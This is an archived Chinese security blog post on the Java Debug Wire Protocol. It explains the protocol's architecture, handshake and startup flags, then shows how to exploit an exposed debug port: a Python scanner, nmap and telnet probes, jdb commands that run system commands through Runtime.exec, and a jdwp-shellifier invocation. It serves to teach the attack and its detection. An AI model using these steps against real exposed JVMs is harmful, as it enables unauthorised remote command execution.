---
title: JDWP
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/08/jdwp
published_at: '2025-08-19'
archived_at: '2026-12-29'
category: 13-network-system
tags:
- Java
- JDWP
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:d4126b777222d9c6077ab72d9c57cc8d6bbbbcb0f61c58d18e92ad7c9d6806b0
---

> **原文标题**：JDWP
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/08/jdwp>
> **发布日期**：2025-08-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Concept

JDWP(Java Debug Wire Protocol)是一个为 Java 调试而设计的通讯交互协议,它定义了调试器(Debugger)和被调试 JVM(Debuggee)进程之间的交互数据的传递格式,它详细完整地定义了请求命令、回应数据和错误代码,保证了调试端和被调试端之间通信通畅。JDWP 是 JVM 或者类 JVM 的虚拟机都支持的一种协议,通过该协议,Debugger 端和被调试 JVM 之间进行通信,可以获取被调试 JVM 的包括类、对象、线程等信息

JPDA(Java Platform Debugger Architecture),即 Java 平台调试体系架构,系统架构如下

![img_v3_02p3_83c752cd-2878-468d-a2eb-16c5bbfd2e6g.jpg](./images/01.webp)

1.JVMTI(Java VM Tool Interface) 即 JVM 工具接口,Debuggee 即被调试者是由被调试的应用程序(未显示)、运行应用程序的 VM 和调试器后端组成。为了可远程调试JVM 实例必须使用命令行参数 `-Xdebug` 以及参数 `-Xrunjdwp` (或 `-agentlib`)显式启动。其中调试器后端是使用 JVMTI 来定义 JVM 提供的调试服务

2.JDWP(Java Debug Wire Protocol) 是 Debugger 和 JVM 实例之间的通信协议

3.JDI(Java Debug Interface) 即 Java 调试接口,是 JDWP 协议的客户端,调试器通过其来远程调试目标 JVM 中的应用

## Environment Setup

Windows 的话直接用 tomcat 的就行,只需要在 `bin\startup.bat` 文件中添加如下代码开启debug模式

```shell
SET CATALINA_OPTS=-server -Xdebug -Xnoagent -Djava.compiler=NONE -Xrunjdwp:transport=dt_socket,server=y,suspend=n,address=8000
```

![image.png](./images/02.webp)

然后用 jdb 去 attach

```bash
jdb -connect com.sun.jdi.SocketAttach:hostname=127.0.0.1,port=8000
```

![image.png](./images/03.webp)

## Communication Process

JDWP 通信大致可分为两个阶段:握手和应答,握手是在传输层连接建立完成后做的第一件事,JDWP的握手过程非常简单,我们可以使用 Wireshark 抓包来看看握手包,主要查看 TCP 协议,首先Debugger端会发送 14 bytes 的字符串 “JDWP-Handshake” 到被调试JVM端

![image.png](./images/04.webp)

而被调试JVM端同样会回复 “JDWP-Handshake” 字符串,这样就完成了握手过程

![image.png](./images/05.webp)

握手完成后,Debugger 端和被调试的 JVM 端就可以进行通信了,JDWP 是通过发送命令包 (Command Packet) 和回复包 (Reply Packet) 进行通信的,不过 Debugger 端和被调试 JVM端都有可能发送Command Packet,Debugger 端通过发送 Command Packet 获取被调试JVM端的信息以及控制程序的执行,被调试JVM端通过发送 Command Packet 通知 Debugger端某些事件的发生如到达断点或是产生异常

Reply Packet 是用来回复 Command Packet 该命令是否执行成功,如果成功 Reply Packet 还有可能包含 Command Packet 请求的数据,比如当前的线程信息或者变量的值,从被调试JVM端发送的事件消息是不需要回复的,JDWP 是异步的,Command Packet 的发送方不需要等待接收到 Reply Packet 就可以继续发送下一个 Command Packet,然后关于数据包的详细格式可以看[此文](https://forum.butian.net/share/1232)

## Debug Command

对于 Java 1.3版本使用命令:

```shell
java -Xnoagent -Djava.compiler=NONE -Xdebug -Xrunjdwp:transport=dt_socket,server=y,suspend=n,address=8000
```

对于 Java 1.4版本使用命令:

```shell
java -Xdebug -Xrunjdwp:transport=dt_socket,server=y,suspend=n,address=8000
```

对于 Java 1.5 或更高版本使用命令:

```shell
java -agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=8000
```

由于 Java 9.0 JDWP 默认只支持本地连接,对于远程调试,应该使用 `*:` 地址运行程序：

```shell
java -agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=*:8000
```

使用 Maven 调试 Spring Boot 应用程序：

```shell
mvn spring-boot:run -Drun.jvmArguments=**"-Xdebug -Xrunjdwp:transport=dt_socket,server=y,suspend=y,address=8001"
```

使用maven启动应用程序,执行mvnDebug命令,在启动应用程序的同时会自动配置远程调试,我们只需在端口 8000 上附加调试器即可

可选参数介绍：

- **transport**:指定运行的被调试应用程序和调试器之间的通信协议,有如下可选值：
  - dt_socket:采用socket方式连接
  - dt_shmem:采用共享内存的方式连接,仅仅支持windows平台
- **server**:指定当前应用是否作为调试服务端,默认的值为n,表示当前应用作为客户端。如果要将当前应用作为被调试应用,设置该值为y,如果要将当前应用作为客户端,作为调试的发起者,设置该值为n
- **address**:指定监听的端口,此端口不能和项目同一个端口且未被占用以及对外开放。
- **suspend**:当前应用启动后,是否阻塞应用直到被连接,默认值为y(阻塞),大部分情况下这个值应该为n,即不需要阻塞等待连接。一个可能为y的应用场景是程序在启动时出现了一个故障,为了调试,必须等到调试方连接上来后程序再启动。
- **onthrow**:该参数的意思是当程序抛出指定异常时,则中断调试。
- **onuncaught**:当程序抛出未捕获异常时是否中断调试,默认值为n。
- **launch**:当调试中断时执行的程序
- **timeout**:超时时间(ms毫秒),当设置 suspend=y 时该参数表示等待连接的超时时间；当设置 suspend=n 时该参数表示连接后的使用超时时间

## Exploitation

**Vulnerability detection**

常见的探测方式的原理都是一样的,都是向目标端口连接后发送 `JDWP-Handshake`,如果目标服务直接返回一样的内容则说明是JDWP服务

1.Nmap 扫描

扫描会识别到 JDWP 服务并且有对应的 JDK 版本

```bash
nmap -sT -sV x.x.x.x -p xxxx
```

2.Telnet

使用 Telnet 进行探测需要马上输入 `JDWP-Handshake`,然后如果服务端返回一样的内容那就证明是

```bash
telnet x.x.x.x xxxx
```

3.脚本探测

这里用 Python 写的,原理都一样就不赘述

```python
import socket

def check_jdwp(host, port, timeout=5):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
            client.settimeout(timeout)
            client.connect((host,port))
            client.sendall(b"JDWP-Handshake")
            response = client.recv(1024)

            if response == b"JDWP-Handshake":
                print(f"{host}:{port} JDWP Service Detected")
                return True
            else:
                print(f"{host}:{port} Unexpected response: {response}")
                return False
    except socket.timeout:
        print(f"{host}:{port} Connection timed out")
    except Exception as e:
        print(f"{host}:{port} Connection failed:{e}")
    return False
if __name__ == "__main__":
    check_jdwp("xxxxx", xxxx)
```

### JDB

检测到确实存在之后就可以用 jdb 远程连接 JDWP 服务

```bash
jdb -connect com.sun.jdi.SocketAttach:hostname=xxxx,port=xxxx
```

![image](./images/06.webp)

然后执行 `threads` 查看所有线程

![image](./images/07.webp)

然后执行 `thread <thread id>` 指定线程,如执行 `thread 0x1` 选择一个 sleeping 的线程,然后执行 `stepi` 进入该线程(`stepi` 用于执行当前指定,启动休眠的进程),然后可以通过 `print|dump|eval` 执行 Java 表达式然后 RCE

```java
eval java.lang.Runtime.getRuntime().exec("whoami")
```

这里是使用 `java.lang.Runtime` 去执行系统命令,可以看到成功返回 Process 对象,但是使用 `java.lang.Runtime` 执行系统命令的时候要注意如果执行的命令中包含特殊符号那命令就可能执行不成功,解决办法是要对命令进行编码,也可以用该[网站](https://ares-x.com/tools/runtime-exec/)

### jdwp-shellifier

这里直接根据参考的文章一起来看看这个改完后的[脚本](https://github.com/r3change/jdwp-shellifier),原始的那个脚本现在一看已经删库了,改造完的实现了回显的功能, `jdwp-shellifier` 脚本执行命令默认是没有回显的因为脚本是使用 Runtime 类的 exec 方法执行命令,仅实现了执行命令的功能并,在 java 中要实现回显可以使用下面的命令

```java
Process process = Runtime.getRuntime().exec("id");
InputStream input = process.getInputStream();
InputStreamReader isr = new InputStreamReader(input);
BufferedReader br = new BufferedReader(isr);
String line = null;
while ((line = br.readLine()) != null) {
    System.out.println(line);
}
```

那这里的改造就是主要是根据上面的代码的步骤来实现回显,从执行命令会返回一个 Process 对象开始,然后调用 `getInputStream()` 方法,这里要调用方法都是需要先向被调试 JVM 端发送命令来调取指定对象的制定方法然后再掺入方法的 methodId 来执行(就是先获取信息后执行方法调用,调用成功就会返回执行的方法的对象 ID),然后构造个新的 `InputStreamReader` 实例化对象也适合上面写的一样的流程,然后再 `BufferedReader` 实例化对象,同样是调用指定构造方法,最后一步就是循环调用 `readLine` 方法,逐行读取命令执行的结果

整个脚本的核心流程分析可以看[文章](https://forum.butian.net/share/1232),这里主要看看 `runtime_exec` 方法,首先调用 `get_class_by_name` 方法,用于从前面获取到的目标JVM所有类信息中提取出 `java.lang.Runtime` 类信息,然后调用 `get_methods` 方法,在这个方法中会向目标JVM发送命令根据 `Runtime` 类的 `refTypeId` 获取类中所有方法的信息,接下来调用 `get_method_by_name("getRuntime")` 方法用于从获取到的所有方法信息中提取 `getRuntime` 方法的信息,然后用 `send_event` 方法用于在频繁调用的方法上设置断点,当我们没有指定断点时,默认是在 `java.net.ServerSocket.accept()` 方法加上断点,设置在 `java.lang.String.indexOf()` 方法上加断点脚本执行会更快速,下一步是调用 `resumevm` 方法用于恢复被挂起或停止的程序运行,然后等待程序运行至断点处,当断点触发时就可以得到被调试方法所运行的线程ID,最后调用 `clear_event` 方法清除断点,如果我们指定了要执行的命令,接下来就会调用 `runtime_exec_payload` 方法执行我们自定义的命令

`runtime_exec_payload` 方法则是调用了 `createstring` 方法用于将要执行的命令在目标JVM中创建为字符串对象,然后调用了 `invokestatic` 方法,用于调用Runtime类的静态方法 `getRuntime` 方法,来获取一个Runtime实例对象,然后调用了 `get_method_by_name` 方法用于从获取exec方法的信息,最后调用 `invoke` 方法用于调用Runtime对象的exec方法执行我们的命令

然后来测试一下用脚本来 RCE

```bash
python2 jdwp-shellifier.py -t 127.0.0.1 -p 8000 --break-on "java.lang.String.indexOf" --cmd "id"
```

![image.png](./images/08.webp)

本文参考:

<https://github.com/Y4tacker/JavaSec/blob/main/1.%E5%9F%BA%E7%A1%80%E7%9F%A5%E8%AF%86/JDWP%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C/%E6%B5%85%E6%9E%90JDWP%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20%5B%20Mi1k7ea%20%5D.pdf>

<https://forum.butian.net/share/1232>
